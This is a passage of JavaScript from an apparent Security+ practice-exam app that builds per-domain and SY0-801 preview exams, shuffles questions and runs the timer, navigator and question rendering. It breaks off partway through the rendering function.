// PER-DOMAIN EXAMS: three disjoint 30-question sets per domain
// ============================================================
const DOMAIN_EXAM_COUNT=3, DOMAIN_EXAM_MCQ=27, DOMAIN_EXAM_PBQ=3;
const DOMAIN_EXAM_SEED={'1.0':0x1A11BEEF,'2.0':0x2B22BEEF,'3.0':0x3C33BEEF,'4.0':0x4D44BEEF,'5.0':0x5E55BEEF};
// Three exams per domain, each sampling the whole domain. Items are grouped by
// sub-objective, given a proportional quota per exam, then dealt round-robin so
// no single objective dominates one exam.
function _seededGroupRoundRobin(list, seed, keyFn){
  const groups={};
  list.forEach(q=>{ const k=keyFn(q); (groups[k]=groups[k]||[]).push(q); });
  const keys=Object.keys(groups).sort();
  keys.forEach((k,i)=>{ groups[k]=seededShuffle(groups[k], (seed + 0x9E37*i)>>>0); });
  const out=[];
  const max=Math.max(0,...keys.map(k=>groups[k].length));
  for(let r=0;r<max;r++) for(const k of keys) if(r<groups[k].length) out.push(groups[k][r]);
  return {groups,keys,out};
}
function _domainExamBuckets(list, seed, perExam, exams){
  const {groups,keys}=_seededGroupRoundRobin(list, seed, q=>q.obj);
  const total=list.length, need=perExam*exams;
  const quota={}; let assigned=0;
  keys.forEach(k=>{ quota[k]=total?Math.floor(need*groups[k].length/total):0; assigned+=quota[k]; });
  const frac=k=>need*groups[k].length/total-quota[k];
  const ranked=keys.slice().sort((a,b)=>frac(b)-frac(a));
  let rem=need-assigned, i=0;
  while(rem>0 && ranked.length){ quota[ranked[i%ranked.length]]++; rem--; i++; }
  const seq=[]; let more=true;
  for(let r=0; more; r++){
    more=false;
    // rotate the key order each rank so the modulo-3 deal does not always
    // send the same objectives to the same exam
    for(let j=0;j<keys.length;j++){
      const k=keys[(j+r)%keys.length];
      if(r<quota[k]){ seq.push(groups[k][r]); more=true; }
    }
  }
  const buckets=Array.from({length:exams},()=>[]);
  seq.forEach((q,idx)=>buckets[idx%exams].push(q));
  return buckets;
}
let _DOMAIN_EXAM_POOLS=null;
function _domainExamPools(){
  if(_DOMAIN_EXAM_POOLS) return _DOMAIN_EXAM_POOLS;
  const out={};
  Object.keys(DOMAINS).forEach(d=>{
    const seed=DOMAIN_EXAM_SEED[d]||0x701;
    const mcB= _domainExamBuckets(SEED_QUESTIONS.filter(q=>q.domain===d), seed, DOMAIN_EXAM_MCQ, DOMAIN_EXAM_COUNT);
    const {out:pbqSeq}=_seededGroupRoundRobin(PBQ_EXAM_POOL.filter(q=>q.domain===d), seed^0x5A5A, q=>q.type);
    const pbqB=Array.from({length:DOMAIN_EXAM_COUNT},()=>[]);
    pbqSeq.slice(0, DOMAIN_EXAM_PBQ*DOMAIN_EXAM_COUNT).forEach((q,i)=>pbqB[i%DOMAIN_EXAM_COUNT].push(q));
    out[d]={mcq:mcB, pbq:pbqB};
  });
  return (_DOMAIN_EXAM_POOLS=out);
}
function domainExamParts(d,k){
  const pool=_domainExamPools()[d];
  if(!pool) return null;
  return {mcq:pool.mcq[k-1]||[], pbq:pool.pbq[k-1]||[]};
}
function domainExamIds(d,k){
  const parts=domainExamParts(d,k);
  if(!parts) return [];
  const ids=parts.mcq.map(q=>q.id);
  if(PREFS.pbqFirst!==false) return [...parts.pbq.map(q=>q.id), ...ids];
  parts.pbq.forEach((q,i)=>{ ids.splice(Math.min(ids.length, 8+i*9), 0, q.id); });
  return ids;
}
function launchDomainExam(d,k){
  const ids=domainExamIds(d,k);
  if(!ids.length) return;
  const label=`Domain ${String(d).replace('.0','')} · Exam ${k}`;
  launchSession({mode:'exam',count:ids.length,timeLimit:1800,explain:false,label,
    launchOpts:{mcq:true,pbq:false,explicitIds:ids}});
}
function domainExamSections(){
  return Object.keys(DOMAINS).map(d=>{
    const pool=_domainExamPools()[d]||{mcq:[],pbq:[]};
    const cards=[];
    for(let k=1;k<=DOMAIN_EXAM_COUNT;k++){
      const mc=(pool.mcq[k-1]||[]).length;
      const pb=(pool.pbq[k-1]||[]).length;
      const total=mc+pb;
      cards.push(`<button class="set-card" data-on-click="launchDomainExam('${d}',${k})"${total<20?' disabled':''}>
        <div class="k">Domain ${String(d).replace('.0','')} · Exam ${k}</div>
        <div class="n">${total} <em>questions</em></div>
        <div class="d">${mc} MCQs${pb?` · ${pb} PBQs`:''} · 30 min</div>
      </button>`);
    }
    return `<h3 class="section-label">Domain ${String(d).replace('.0','')} · ${DOMAINS[d]}</h3>
      <div class="set-grid">${cards.join('')}</div>`;
  }).join('');
}

// Interleave PBQs into the 90-item form using seeded per-PBQ segments so they
// are spread through the exam instead of clustered at the front.
function buildStrictExamOrder(pbqs, mcqs, variantId){
  const total=90, n=pbqs.length;
  if(!n) return mcqs.slice(0,total);
  if(PREFS.pbqFirst!==false) return [...pbqs, ...mcqs].slice(0,total);
  const rnd=mulberry32(((variantId*0x9E3779B1)^0x85EBCA6B)>>>0);
  const seg=total/n, slots=[];
  for(let i=0;i<n;i++){
    const lo=Math.floor(i*seg)+1;
    const hi=Math.max(lo, Math.min(total-2, Math.floor((i+1)*seg)-1));
    let pos=lo+Math.floor(rnd()*Math.max(1,hi-lo+1));
    pos=Math.max(1, Math.min(total-2, pos));
    let guard=0;
    while(slots.indexOf(pos)!==-1 && guard++<total) pos=pos>=total-2?1:pos+1;
    slots.push(pos);
  }
  slots.sort((a,b)=>a-b);
  const order=[]; let pi=0, mi=0;
  for(let i=0;i<total;i++){
    if(pi<n && slots[pi]===i) order.push(pbqs[pi++]);
    else if(mi<mcqs.length) order.push(mcqs[mi++]);
  }
  while(order.length<total && mi<mcqs.length) order.push(mcqs[mi++]);
  return order.slice(0,total);
}

// Firewall rows carry usable defaults; seed them so an untouched-but-valid
// configuration is graded instead of silently scoring zero.
function seedPBQDefaults(){
  (S.questions||[]).forEach(q=>{
    if(S.answers[q.id]!==undefined) return;
    if(q.type==='pbq-firewall'){
      const a={}; q.rules.forEach(r=>{ if(!r.locked) a[r.id]=r.action; });
      if(Object.keys(a).length) S.answers[q.id]=a;
    }
  });
}

function _shuffleQuestion(q){
  const letters='ABCDEFGH';
  if(q.options){
    const original=shuffle(q.options);
    const map={};
    original.forEach((o,i)=>{ map[o.id]=letters[i]||o.id; });
    const options=original.map((o,i)=>({...o,id:letters[i]||o.id}));
    let whyWrong=q.whyWrong;
    if(whyWrong){
      const remapped={};
      Object.entries(whyWrong).forEach(([k,v])=>{ remapped[map[k]||k]=v; });
      whyWrong=remapped;
    }
    return {...q, options, whyWrong};
  }
  switch(q.type){
    case 'pbq-sequence': return {...q, items: shuffle(q.items)};
    case 'pbq-crypto': return {...q, nodes: q.nodes.map(n=>({...n, options: shuffle(n.options)}))};
    case 'pbq-placement': return {...q, items: shuffle(q.items)};
    case 'pbq-compliance': return {...q, frameworks: shuffle(q.frameworks)};
    case 'pbq-log': return {...q,
      attackTypes: shuffle(q.attackTypes), remediations: shuffle(q.remediations), affectedAssets: shuffle(q.affectedAssets)};
    case 'pbq-vulnscan': return {...q, remediationOptions: shuffle(q.remediationOptions)};
    case 'pbq-terminal':
    case 'pbq-packet': return {...q, tasks: q.tasks.map(t=>({...t, options: shuffle(t.options)}))};
    default: return q;
  }
}


// ============================================================
// SY0-801 PREVIEW: TRACK HELPERS AND EXAM ASSEMBLY
// ============================================================
function domLabel(d){
  const map=S.examTrack==='801'?SY801_DOMAINS:DOMAINS;
  return map[d]||DOMAINS[d]||d;
}
function _syncTrackChrome(){
  const ex=document.getElementById('exam-screen');
  if(ex) ex.setAttribute('data-track', S.examTrack==='801'?'801':'701');
  const chip=document.getElementById('x-mode-chip');
  if(!chip) return;
  if(S.examTrack==='801') chip.textContent='SY0-801 · Experimental';
  else chip.textContent=S.sessionLabel||(S.mode==='exam'?'Exam':'Study');
}

// V7 objective -> V8 objective. SY0-801 keeps most V7 content but renumbers
// Domain 4 and folds V7 concepts/mitigations into 1.1 and 4.1.
const V7_TO_V8={'1.1':'1.1','1.2':'1.1','1.3':'1.2','1.4':'1.3',
  '2.1':'2.2','2.2':'2.3','2.3':'2.4','2.4':'2.5','2.5':'4.1',
  '3.1':'3.1','3.2':'3.2','3.3':'3.3','3.4':'3.4',
  '4.1':'4.1','4.2':'4.2','4.3':'4.3','4.4':'4.4','4.5':'4.1',
  '4.6':'4.5','4.7':'4.6','4.8':'4.7','4.9':'4.8',
  '5.1':'5.1','5.2':'5.2','5.3':'5.3','5.4':'5.4','5.5':'5.5','5.6':'5.6'};

function carryTo801(q){
  const obj=V7_TO_V8[q.obj]||q.obj;
  const dom=String(obj).split('.')[0]+'.0';
  const title=SY801_OBJECTIVES[obj]||'';
  return Object.assign({},q,{exam:'801',carried:true,v7obj:q.obj,obj,domain:dom,
    reference:'SY0-801 objective '+obj+' - '+title+' (carried forward from V7)'});
}
function sy801CarriedPool(){ return SEED_QUESTIONS.map(carryTo801); }

function _sy801PBQs(variant){
  const native=seededShuffle(SY801_PBQS,0x8012000+(variant||1));
  const core=['pbq002','pbq007'].map(id=>PBQ_SEEDS.find(q=>q.id===id)).filter(Boolean);
  return [...native, ...core];
}

function buildSY801Questions(){
  const opts=S.launchOpts||{};
  if(Array.isArray(opts.explicitIds)){
    const idx=_qIndex();
    S.questions=opts.explicitIds.map(id=>idx[id]).filter(Boolean)
      .map(q=>q.exam==='801'?q:carryTo801(q));
    S.timeRemaining=0;S.showExplanations=true;
    return;
  }
  if(S.mode==='exam'){
    const variant=S.examVariant||1;
    const pbqs=_sy801PBQs(variant);
    const need=90-pbqs.length;
    const native=seededShuffle(SY801_MCQS,0x8010000+variant);
    const carried=seededShuffle(sy801CarriedPool(),0x8011000+variant);
    const targets={};let sum=0;
    Object.keys(SY801_WEIGHTS).forEach(d=>{targets[d]=Math.round(need*SY801_WEIGHTS[d]/100);sum+=targets[d];});
    let drift=need-sum,guard=0;const keys=Object.keys(targets);
    while(drift!==0&&guard++<20){const d=keys[guard%keys.length];drift>0?(targets[d]++,drift--):(targets[d]--,drift++);}
    const picked=[],used=new Set();
    const take=(pool,d,limit)=>{
      let left=limit;
      for(const q of pool){
        if(left<=0)break;
        if(q.domain!==d||used.has(q.id))continue;
        picked.push(q);used.add(q.id);left--;
      }
      return limit-left;
    };
    keys.forEach(d=>{
      let got=take(native,d,targets[d]);
      take(carried,d,targets[d]-got);
    });
    const rest=seededShuffle([...native,...carried],0x8013000+variant);
    for(const q of rest){ if(picked.length>=need)break; if(used.has(q.id))continue; picked.push(q);used.add(q.id); }
    S.questions=buildStrictExamOrder(pbqs.map(q=>Object.assign({},q,{_isPBQ:true})),picked.slice(0,need),variant+7);
    S.timeRemaining=5400;
    S.sessionLabel=S.sessionLabel||'SY0-801 Preview';
  } else {
    let pool=SY801_MCQS.slice();
    if(S.sy801Tag) pool=pool.filter(q=>q.tag===S.sy801Tag);
    if(S.studyDomain&&S.studyDomain!=='all') pool=pool.filter(q=>q.domain===S.studyDomain);
    if(!pool.length) pool=SY801_MCQS.slice();
    const want=Math.max(1,Number(S.studyCount)||15);
    let qs=shuffle(pool).slice(0,want);
    const pbqCount=S.sy801Tag?0:(opts.pbqCount!=null?Number(opts.pbqCount):0);
    if(pbqCount>0){
      let pPool=SY801_PBQS.filter(q=>!S.studyDomain||S.studyDomain==='all'||q.domain===S.studyDomain);
      if(!pPool.length)pPool=SY801_PBQS.slice();
      qs=[...qs.slice(0,Math.max(0,want-pbqCount)),...shuffle(pPool).slice(0,pbqCount)];
    }
    S.questions=shuffle(qs);
    S.timeRemaining=0;
    S.showExplanations=true;
  }
}

function launchSY801(cfg){
  const base={mode:'exam',track:'801',variant:1,label:'SY0-801 Preview'};
  launchSession(Object.assign(base,cfg||{}));
}

function sy801Counts(){
  const byObj={},byDom={};
  SY801_MCQS.forEach(q=>{
    byObj[q.obj]=(byObj[q.obj]||0)+1;
    byDom[q.domain]=(byDom[q.domain]||0)+1;
  });
  return {byObj,byDom};
}

function renderSY801(){
  const {byObj,byDom}=sy801Counts();
  const newCount=SY801_MCQS.filter(q=>q.tag==='new').length;
  const root=$('sy801-root');
  if(!root)return;
  const weightKeys=Object.keys(SY801_DOMAINS);
  const wbars=weightKeys.map(d=>{
    const v7=DOMAIN_WEIGHTS[d],v8=SY801_WEIGHTS[d];
    return `<div class="wbar"><span class="d">${d.replace('.0','')}</span>
      <div class="t"><div class="f701" style="width:${v7/30*100}%"></div><div class="f801" style="width:${v8/30*100}%"></div></div>
      <span class="n"><b>${v8}%</b> <span style="color:var(--text-dim)">vs ${v7}%</span></span></div>`;
  }).join('');

  const groups=weightKeys.map(d=>{
    const objs=Object.keys(SY801_OBJECTIVES).filter(o=>o.startsWith(d.replace('.0','.')));
    const rows=objs.map(o=>{
      const n=byObj[o]||0;
      return `<div class="obj-row"><span class="num">${o}</span>
        <span class="txt">${esc(SY801_OBJECTIVES[o])}</span>
        <span class="cnt">${n} item${n===1?'':'s'}</span>
        <button class="chip" data-on-click="launchSY801({mode:'study',count:12,domain:'${d}',explain:true,label:'SY0-801 · ${o} drill'})">Drill</button></div>`;
    }).join('');
    return `<div class="obj-group">
      <div class="obj-group-h"><b>${esc(SY801_DOMAINS[d])}</b><span class="pct">${SY801_WEIGHTS[d]}%</span></div>
      ${rows}</div>`;
  }).join('');

  root.innerHTML=`
  <div class="exp-wrap">
    <div class="tab-head">
      <div class="tab-eyebrow">Experimental · ${SY801_META.code} ${SY801_META.version}</div>
      <h1 class="tab-title" tabindex="-1">SY0-801 Preview</h1>
      <div class="tab-sub">Mapped to CompTIA's published V8 exam objectives (document ${SY801_META.objectives}). ${SY801_MCQS.length} MCQs and ${SY801_PBQS.length} PBQs written for this page, plus V7 items carried forward with renumbered objectives.</div>
    </div>

    <div class="exp-banner">
      <svg class="ico"><use href="#i-alert"/></svg>
      <div>
        <b>Experimental · unofficial · not affiliated with CompTIA</b>
        <p>Built ${SY801_META.built} from the objective list CompTIA publishes at
        <a href="https://${SY801_META.source}" target="_blank" rel="noopener">${SY801_META.source}</a>.
        The exam launches ${SY801_META.launch}; content, weighting and question style are inferred from the published objectives and may change after launch.
        Scores here are practice only and do not predict the live exam. Keep using the SY0-701 forms as your primary baseline until you have booked V8.</p>
      </div>
    </div>

    <div class="exp-facts">
      <div class="exp-fact"><div class="k">Launch</div><div class="v">17 Nov 2026</div><div class="s">SY0-701 English retires 11 Jun 2027</div></div>
      <div class="exp-fact"><div class="k">Format</div><div class="v">90 / 90</div><div class="s">max questions / minutes</div></div>
      <div class="exp-fact"><div class="k">Passing score</div><div class="v">750</div><div class="s">scale of 100-900</div></div>
      <div class="exp-fact"><div class="k">Objectives</div><div class="v">27</div><div class="s">5 domains, 9 scenario-based</div></div>
      <div class="exp-fact"><div class="k">New objective</div><div class="v">2.6</div><div class="s">AI threats and vulnerabilities</div></div>
    </div>

    <div class="panel" style="margin-bottom:22px">
      <h3>Start an experimental session</h3>
      <div class="quick-grid">
        <button class="quick-card" data-on-click="launchSY801({mode:'exam',variant:1,label:'SY0-801 Preview'})">
          <b><svg class="ico"><use href="#i-exam"/></svg>Full 90-item preview</b><span>90 questions · 90 minutes · 6 PBQs · V8 weights</span></button>
        <button class="quick-card" data-on-click="launchSY801({mode:'study',count:${newCount},tag:'new',explain:true,label:'SY0-801 · New in V8'})">
          <b><svg class="ico"><use href="#i-target"/></svg>New in V8</b><span>${newCount} items on AI, RCS, quishing, negotiation and more</span></button>
        <button class="quick-card" data-on-click="launchSY801({mode:'study',count:20,explain:true,pbqCount:2,label:'SY0-801 · Mixed drill'})">
          <b><svg class="ico"><use href="#i-grid"/></svg>Mixed V8 drill</b><span>20 MCQs with 2 PBQs · untimed</span></button>
        <button class="quick-card" data-on-click="launchSY801({mode:'study',count:12,domain:'2.0',explain:true,label:'SY0-801 · Domain 2 drill'})">
          <b><svg class="ico"><use href="#i-alert"/></svg>Domain 2 drill</b><span>Threats, vulnerabilities and attacks · 24%</span></button>
      </div>
      <div class="cloud-note" style="margin-top:12px">Full preview draws ${SY801_MCQS.length} native V8 items plus carried-forward V7 questions remapped to V8 objective numbers, so the domain weighting matches 16 / 24 / 19 / 27 / 14. Because the native bank is smaller than one form, every preview form uses all ${SY801_MCQS.length} native items; the remaining 20 slots are carried V7 questions, so preview forms share most of their content.</div>
    </div>

    <div class="exp-two">
      <div class="panel">
        <h3>Domain weight: V7 vs V8</h3>
        <div style="font-size:11px;color:var(--text-dim);margin-bottom:12px;display:flex;gap:14px">
          <span><span style="display:inline-block;width:9px;height:9px;background:var(--border-light);border-radius:2px;margin-right:5px"></span>SY0-701</span>
          <span><span style="display:inline-block;width:9px;height:9px;background:var(--accent);border-radius:2px;margin-right:5px"></span>SY0-801</span>
        </div>
        ${wbars}
        <div style="font-size:12px;line-height:1.6;color:var(--text-muted);margin-top:12px">
          Governance loses six points and Domain 1 gains four. Domains 2 and 4 are 51% of the exam, so those are the highest-yield study blocks.
        </div>
      </div>
      <div class="panel">
        <h3>What changed in V8</h3>
        <ul class="exp-changes">${SY801_CHANGES.map(c=>`<li>${esc(c)}</li>`).join('')}</ul>
      </div>
    </div>

    <h3 class="section-label">Objective coverage · ${Object.keys(SY801_OBJECTIVES).length} objectives</h3>
    ${groups}

    <div class="panel" style="margin-top:6px">
      <h3>Provenance and limits</h3>
      <div style="font-size:12px;line-height:1.7;color:var(--text-muted)">
        <div><b>Source:</b> CompTIA Security+ V8 exam objectives, exam number SY0-801, document version ${SY801_META.objectives}, linked from CompTIA's Security+ V8 page.</div>
        <div><b>Exam facts:</b> up to 90 questions, 90 minutes, 750 on a 100-900 scale, English only at launch. CompTIA dates the launch "on or around 17 November 2026"; confirm before booking.</div>
        <div><b>Built:</b> ${SY801_META.built}, ahead of the launch, after the objective list was published.</div>
        <div><b>Scope:</b> Every item on this page maps to a published objective or sub-bullet. There is no dump content and no reconstructed live exam material.</div>
        <div><b>Limits:</b> Question style, difficulty mix and PBQ formats are our own approximation. V7 questions carried into this section keep their original wording, with objective numbers remapped to V8.</div>
      </div>
    </div>
  </div>`;
}

function buildExamQuestions() {
  if (S.examTrack === '801') {
    buildSY801Questions();
    S.questions = S.questions.map(_shuffleQuestion);
    return;
  }
  const mode = S.mode;
  if (mode === 'exam') {
    // Fixed-id exam sets (per-domain exams) keep exam-mode scoring and review
    // while drawing an exact, pre-computed question list.
    const fixed = (S.launchOpts||{}).explicitIds;
    if (Array.isArray(fixed)) {
      const idx = _qIndex();
      S.questions = fixed.map(id => idx[id]).filter(Boolean).map(_shuffleQuestion);
      S.timeRemaining = 5400;
      S.sessionLabel = S.sessionLabel || 'Exam';
      return;
    }
    const variant = EXAM_VARIANTS.find(v=>v.id===(S.examVariant||1)) || EXAM_VARIANTS[0];
    const formPBQs = pbqForms()[variant.id-1] || [];
    const need = 90 - formPBQs.length;
    const mcqs = (mcqForms()[variant.id-1] || []).slice(0, need);
    S.questions = buildStrictExamOrder(formPBQs.map(q=>({...q,_isPBQ:true})), mcqs, variant.id);
    S.timeRemaining = 5400;
    S.sessionLabel = S.sessionLabel || variant.label;
  } else {
    const count = S.studyCount;
    const domain = S.studyDomain;
    const allQ = shuffle([...SEED_QUESTIONS]);
    const allPBQ = shuffle([...PBQ_EXAM_POOL]);
    let pool = domain==='all' ? allQ : allQ.filter(q=>q.domain===domain);
    let pbqPool = domain==='all' ? allPBQ : allPBQ.filter(q=>q.domain===domain);
    const opts = S.launchOpts || {};
    const typeMCQ = ('mcq' in opts) ? !!opts.mcq : true;
    const typePBQ = ('pbq' in opts) ? !!opts.pbq : true;
    if (Array.isArray(opts.explicitIds)) {
      const idx = _qIndex();
      S.questions = opts.explicitIds.map(id => idx[id]).filter(Boolean);
      S.timeRemaining = 0;
      S.showExplanations = true;
    } else {
      let qs = [];
      let pbqCount = 0;
      if (typePBQ && pbqPool.length) {
        if (opts.pbqOnly) pbqCount = count;
        else if (opts.pbqCount != null) pbqCount = Math.max(0, Math.min(count, Number(opts.pbqCount)||0));
        else pbqCount = Math.min(2, count);
        pbqCount = Math.min(pbqCount, pbqPool.length);
      }
      if (typeMCQ) {
        const needMcq = Math.max(0, count - pbqCount);
        if (domain!=='all') {
          // keep domain balance across all five areas when the drill is untargeted
        }
        qs = pool.slice(0, needMcq);
        // top up from the full bank if a domain filter starved the pool
        if (qs.length < needMcq) {
          const extra = allQ.filter(q=>!qs.some(x=>x.id===q.id)).slice(0, needMcq-qs.length);
          qs = [...qs, ...extra];
        }
      }
      if (pbqCount>0) qs = [...qs, ...pbqPool.slice(0,pbqCount)];
      S.questions = shuffle(qs).slice(0,count);
      S.timeRemaining = 0;
      S.showExplanations = true;
    }
  }
  S.questions = S.questions.map(_shuffleQuestion);
}

// ============================================================
// TIMER
// ============================================================
function startTimer() {
  if (S.timerHandle) clearInterval(S.timerHandle);
  updateTimer();
  if (!S.timeRemaining) { $('timer').textContent='∞'; return; }
  S.timerHandle = setInterval(() => {
    S.timeRemaining--;
    updateTimer();
    _announceTime(S.timeRemaining);
    if (S.timeRemaining===60 && !S.timeWarnShown) { S.timeWarnShown=true; openModal('modal-time-warn'); }
    if (S.timeRemaining<=0) { clearInterval(S.timerHandle); submitExam(); }
  }, 1000);
}

function updateTimer() {
  const t = S.timeRemaining;
  const timed = t>0 || !!S.timeLimit || S.mode==='exam';
  const m = Math.floor(t/60), s = t%60;
  const display = `${m}:${String(s).padStart(2,'0')}`;
  const el = $('timer');
  el.textContent = display;
  el.className = 'timer';
  if (timed && t<=PREFS.red) el.classList.add('red');
  else if (timed && t<=PREFS.amber) el.classList.add('amber');
  const wrap=$('timer-wrap');
  if(wrap){
    wrap.classList.toggle('red',timed&&t<=PREFS.red);
    wrap.classList.toggle('amber',timed&&t<=PREFS.amber&&t>PREFS.red);
  }

  // Danger chips when <5min
  if (timed && t<=300) {
    document.querySelectorAll('.q-chip:not(.answered)').forEach(c=>c.classList.add('danger-unanswered'));
  }
}

// ============================================================
// NAVIGATOR
// ============================================================
function buildNavigator() {
  syncDrawer();
  const grid = $('q-grid');
  grid.innerHTML = '';
  S.questions.forEach((q,i) => {
    const chip = document.createElement('button');
    chip.className = 'q-chip';
    chip.textContent = i+1;
    chip.id = `chip-${i}`;
    chip.setAttribute('aria-label',`Question ${i+1}`);
    chip.onclick = () => goTo(i);
    if (q._isPBQ || q.type?.startsWith('pbq')) chip.classList.add('pbq-chip');
    grid.appendChild(chip);
  });
  updateNavigator();
}

let _navFilter='all';
function setNavFilter(f){
  _navFilter=['all','open','flag','pbq'].includes(f)?f:'all';
  document.querySelectorAll('.nav-filter .nf').forEach(b=>{const on=b.dataset.f===_navFilter;b.classList.toggle('on',on);b.setAttribute('aria-pressed',on?'true':'false');});
  updateNavigator();
}
function openKeys(){ openModal('modal-keys'); }
function continueStudy(){ if(S.currentIdx<S.questions.length-1)nextClick(); else triggerEndExam(); }
function updateNavigator() {
  const total = S.questions.length;
  const answered = S.questions.filter(q=>isAnswered(q.id)).length;
  const flagged = S.flags.size;

  S.questions.forEach((q,i) => {
    const chip = $(`chip-${i}`);
    if (!chip) return;
    chip.className = 'q-chip' + (q._isPBQ||q.type?.startsWith('pbq')?' pbq-chip':'');
    if (i===S.currentIdx) chip.classList.add('current');
    else if (isAnswered(q.id) && S.flags.has(q.id)) chip.classList.add('answered','flagged');
    else if (isAnswered(q.id)) chip.classList.add('answered');
    else if (S.flags.has(q.id)) chip.classList.add('flagged');
    if (S.timeRemaining>0 && S.timeRemaining<=300 && !S.reviewMode && !isAnswered(q.id) && i!==S.currentIdx) chip.classList.add('danger-unanswered');
    const isP=!!(q._isPBQ||String(q.type||'').startsWith('pbq'));
    const match=_navFilter==='all'||(_navFilter==='open'&&!isAnswered(q.id))||(_navFilter==='flag'&&S.flags.has(q.id))||(_navFilter==='pbq'&&isP);
    chip.classList.toggle('dimmed',!match);
    chip.setAttribute('aria-label',`Question ${i+1}${isP?', PBQ':''}${isAnswered(q.id)?', answered':', unanswered'}${S.flags.has(q.id)?', flagged':''}`);
    if(i===S.currentIdx)chip.setAttribute('aria-current','true'); else chip.removeAttribute('aria-current');
  });

  $('sb-answered').textContent = `${answered}/${total}`;
  const _gl=$('xb-grid-lbl'); if(_gl) _gl.textContent=`${answered}/${total}`;
  const pf=$('x-progress-fill'); if(pf) pf.style.width=(total?answered/total*100:0)+'%';
  $('sb-flagged').textContent = flagged;
  $('sb-remaining').textContent = total-answered;
  updateDomainCoverage();
}

function updateDomainCoverage() {
  const rows = $('cov-rows');
  if (!rows) return;
  if (!rows.dataset.built) {
    rows.innerHTML = Object.keys(DOMAIN_WEIGHTS).map(d =>
      `<div class="cov-row"><span class="cl">${d.replace('.0','')}</span><div class="cov-track"><div class="cov-fill" id="cov-${d}"></div></div><span class="cov-pct" id="covp-${d}">0%</span></div>`
    ).join('');
    rows.dataset.built = '1';
  }
  const agg = {};
  S.questions.forEach(q => {
    if (!q.domain) return;
    const g = agg[q.domain] || (agg[q.domain] = { n:0, a:0 });
    g.n++; if (isAnswered(q.id)) g.a++;
  });
  Object.keys(DOMAIN_WEIGHTS).forEach(d => {
    const g = agg[d];
    const pct = g && g.n ? Math.round(g.a/g.n*100) : 0;
    const f = $('cov-'+d), p = $('covp-'+d);
    if (f) f.style.width = pct+'%';
    if (p) p.textContent = pct+'%';
  });
}

function isAnswered(qid) {
  const a = S.answers[qid];
  if (a===undefined||a===null) return false;
  if (Array.isArray(a)) return a.length>0;
  if (typeof a==='object') return Object.keys(a).length>0;
  return String(a).trim().length>0;
}

// ============================================================
// QUESTION RENDERING
// ============================================================
function renderQ() {
  const q = S.questions[S.currentIdx];
  if (!q) return;

  // Update top bar
  $('tb-domain').textContent = `Domain ${q.domain} — ${domLabel(q.domain)}`;
  $('tb-qcount').textContent = `${S.currentIdx+1} of ${S.questions.length}`;
  const isFlagged = S.flags.has(q.id);
  $('tb-flag-btn').className = 'xbtn xbtn-lg' + (isFlagged?' flagged':'');
  $('flag-label').textContent = isFlagged ? 'Flagged' : 'Flag';

  // Edge arrows
  $('x-prev').disabled = S.currentIdx===0;
  _syncCompactChrome(q, isFlagged);

  const area = $('content-area');
  const _keepScroll = area.scrollTop;
  area.innerHTML = '';

  const card = document.createElement('div');
  card.className = 'q-card';

  // Meta
  const meta = document.createElement('div');
  meta.className = 'q-meta';
  const domTag = document.createElement('span');
  domTag.className = 'q-meta-tag domain';
  domTag.textContent = `Domain ${q.domain}`;
  meta.appendChild(domTag);

  if (q.obj) {
    const objTag = document.createElement('span');
    objTag.className = 'q-meta-tag obj';
    objTag.textContent = `Obj ${q.obj}`;
    meta.appendChild(objTag);
  }

  if (q.type==='mcq-multi') {
    const multiTag = document.createElement('span');
    multiTag.className = 'q-meta-tag multi';
    multiTag.textContent = `Select ${q.selectCount||2}`;
    meta.appendChild(multiTag);
  }

  const isPBQ = q.type?.startsWith('pbq') || q._isPBQ;
  if (isPBQ) {
    const pbqTag = document.createElement('span');
    pbqTag.className = 'q-meta-tag pbq';
    pbqTag.textContent = (S.reviewMode && q.title) ? `PBQ — ${q.title}` : 'Performance-Based Question';
    meta.appendChild(pbqTag);
    if (q.outOfScope) {
      const oos = document.createElement('span');
      oos.className = 'q-meta-tag'; oos.style.cssText='color:var(--warning);background:var(--warning-dim)';
      oos.textContent = 'Beyond SY0-701 scope'; oos.title = q.outOfScope;
      meta.appendChild(oos);
    }
  }
  // attribute hooks so the meta row can be hidden without :has()
  if (![...meta.children].some(t=>!t.classList.contains('domain')&&!t.classList.contains('obj'))) meta.dataset.plain='1';
  if (meta.querySelector('.q-meta-tag.pbq')) meta.dataset.pbq='1';
  card.appendChild(meta);

  // Stem
  const stem = document.createElement('div');
  stem.className = 'q-stem';
  stem.innerHTML = fmt(q.stem||'');
  if (!S.reviewMode) _applyHighlights(q, stem);
  card.appendChild(stem);
  if (q.evidence && !isPBQ) renderEvidence(q, card);

  // Answer interface
  const ans = S.answers[q.id];
  switch(q.type) {
    case 'mcq-single': renderMCQSingle(q, card, ans); break;
    case 'mcq-multi':  renderMCQMulti(q, card, ans); break;
    case 'pbq-firewall': renderPBQFirewall(q, card, ans); break;
    case 'pbq-log':      renderPBQLog(q, card, ans); break;
    case 'pbq-sequence': renderPBQSequence(q, card, ans); break;
    case 'pbq-placement': renderPBQPlacement(q, card, ans); break;
    case 'pbq-compliance': renderPBQCompliance(q, card, ans); break;
    case 'pbq-vulnscan': renderPBQVulnScan(q, card, ans); break;
    case 'pbq-crypto':   renderPBQCrypto(q, card, ans); break;
    case 'pbq-terminal': renderPBQTerminal(q, card, ans); break;
    case 'pbq-packet':   renderPBQPacket(q, card, ans); break;
    default: card.appendChild(Object.assign(document.createElement('p'),{textContent:'Loading...',style:'color:var(--text-muted)'}));
  }

  if (!S.reviewMode && (q.type==='mcq-single'||q.type==='mcq-multi')) _addStrikeButtons(q, card);
  if (!S.reviewMode && S.mode==='study' && S.showExplanations && q.options && isAnswered(q.id)) _markStudyFeedback(q, card);

  if (S.reviewMode) {
    renderReviewChrome(q, card, isPBQ);
    area.appendChild(card);
    area.scrollTop = S._scrollTop ? 0 : _keepScroll;
    S._scrollTop = false;
    updateNavigator();
    return;
  }

  // Hint (available in every mode, recorded in the score report) + study explanation
  if (!isPBQ && q.options) {
    const hintPanel = document.createElement('div');
    hintPanel.className = 'hint-panel';
    hintPanel.id = `hint-${q.id}`;
    if (!S.hintUsed.has(q.id)) {
      const hintBtn = document.createElement('button');
      hintBtn.className = 'hint-btn';
      hintBtn.innerHTML = 'Hint <span class="hint-sub">rules out one wrong option'+(S.mode==='exam'?' · noted in your report':'')+'</span>';
      hintBtn.onclick = () => { S.hintUsed.add(q.id); hintBtn.remove(); showHint(q, hintPanel); };
      card.appendChild(hintBtn);
    } else {
      showHint(q, hintPanel);
    }
    card.appendChild(hintPanel);

    if (S.mode==='study' && S.showExplanations && isAnswered(q.id)) {
      renderExplanation(q, card);
